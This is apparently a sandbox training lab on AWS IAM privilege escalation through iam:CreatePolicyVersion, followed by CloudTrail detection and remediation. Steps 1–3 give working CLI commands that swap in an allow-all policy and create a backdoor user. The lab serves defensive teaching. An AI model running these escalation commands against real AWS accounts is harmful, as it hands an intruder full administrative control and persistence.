# Lab 02 — IAM privilege escalation via policy versions

**Objective:** Start as a "read-only" developer, escalate to full administrator using one overlooked permission, then detect it in CloudTrail and fix the policy.

**MITRE ATT&CK:** T1078.004 Valid Accounts: Cloud · T1098 Account Manipulation · T1580 Cloud Infrastructure Discovery

> Do this only in your own sandbox account. These techniques against an account you are not authorized to test are illegal.

## Background

`csl-developer` has a customer-managed policy that looks mostly read-only, plus `iam:CreatePolicyVersion` on **its own policy**. A new policy version can contain anything, and `--set-as-default` activates it immediately. That's a one-call path to admin, and one of the most commonly cited AWS privilege-escalation techniques.

## 1. Become the developer

```bash
cd terraform/vulnerable
aws configure --profile csl-dev
#   Access key: terraform output -raw developer_access_key_id
#   Secret key: terraform output -raw developer_secret_access_key
#   Region: us-east-1

aws sts get-caller-identity --profile csl-dev
```

## 2. Enumerate your own permissions

```bash
aws iam list-attached-user-policies --user-name csl-developer --profile csl-dev
POLICY_ARN=$(terraform output -raw developer_policy_arn)
VER=$(aws iam get-policy --policy-arn "$POLICY_ARN" --query Policy.DefaultVersionId --output text --profile csl-dev)
aws iam get-policy-version --policy-arn "$POLICY_ARN" --version-id "$VER" --profile csl-dev
```

Confirm you can't do admin things yet:

```bash
aws iam create-user --user-name csl-backdoor --profile csl-dev   # AccessDenied
```

**Question:** Which statement in the policy is dangerous, and why does the `Resource` scoping not save it?

## 3. Escalate

```bash
cat > /tmp/admin.json <<'EOF'
{ "Version": "2012-10-17",
  "Statement": [{ "Effect": "Allow", "Action": "*", "Resource": "*" }] }
EOF

aws iam create-policy-version --policy-arn "$POLICY_ARN" \
  --policy-document file:///tmp/admin.json --set-as-default --profile csl-dev

sleep 10   # IAM is eventually consistent
aws iam list-users --profile csl-dev                                   # now works
aws iam create-user --user-name csl-backdoor --profile csl-dev         # now works
```

You are now an administrator. In a real intrusion, the next steps are usually persistence: a new user, new access keys, or a role with a trust policy pointing at an attacker account.

Clean up the backdoor user now:

```bash
aws iam delete-user --user-name csl-backdoor --profile csl-dev
```

## 4. Detect

If you deployed the hardened stack **before** escalating, the EventBridge rule `csl-iam-privilege-escalation` emails you within a minute or two. Otherwise, use CloudTrail Event history (no setup needed, 90 days, management events):

```bash
aws cloudtrail lookup-events \
  --lookup-attributes AttributeKey=EventName,AttributeValue=CreatePolicyVersion \
  --max-results 5 --query 'Events[].CloudTrailEvent' --output text | python3 -m json.tool
```

Find in the event: `userIdentity.arn`, `sourceIPAddress`, `userAgent`, `requestParameters.setAsDefault`. Then run Athena hunts **H1–H3**.

**Question:** Write a one-line detection rule in plain English that would catch this with very few false positives.

## 5. Remediate

1. Contain: deactivate the developer's key and revert the policy.
   ```bash
   aws iam update-access-key --user-name csl-developer --access-key-id <KEY_ID> --status Inactive
   aws iam set-default-policy-version --policy-arn "$POLICY_ARN" --version-id v1
   aws iam delete-policy-version --policy-arn "$POLICY_ARN" --version-id v2
   ```
2. Fix the design. See `aws_iam_role.developer` in `terraform/hardened/main.tf`:
   - a **role** with MFA required to assume, instead of a user with long-lived keys;
   - least-privilege actions scoped to specific resources;
   - an explicit **Deny** on IAM escalation actions, which overrides any Allow.
3. Organisation-level guardrail: a Service Control Policy or permissions boundary that denies `iam:CreatePolicyVersion` to everyone but a break-glass admin role.

## Going further

Other escalation paths to research and try to build yourself: `iam:PassRole` + `lambda:CreateFunction`, `iam:UpdateAssumeRolePolicy`, `iam:AttachUserPolicy`, `iam:CreateLoginProfile`. Rhino Security Labs' AWS escalation research and the open-source tools Pacu and CloudGoat are good references.
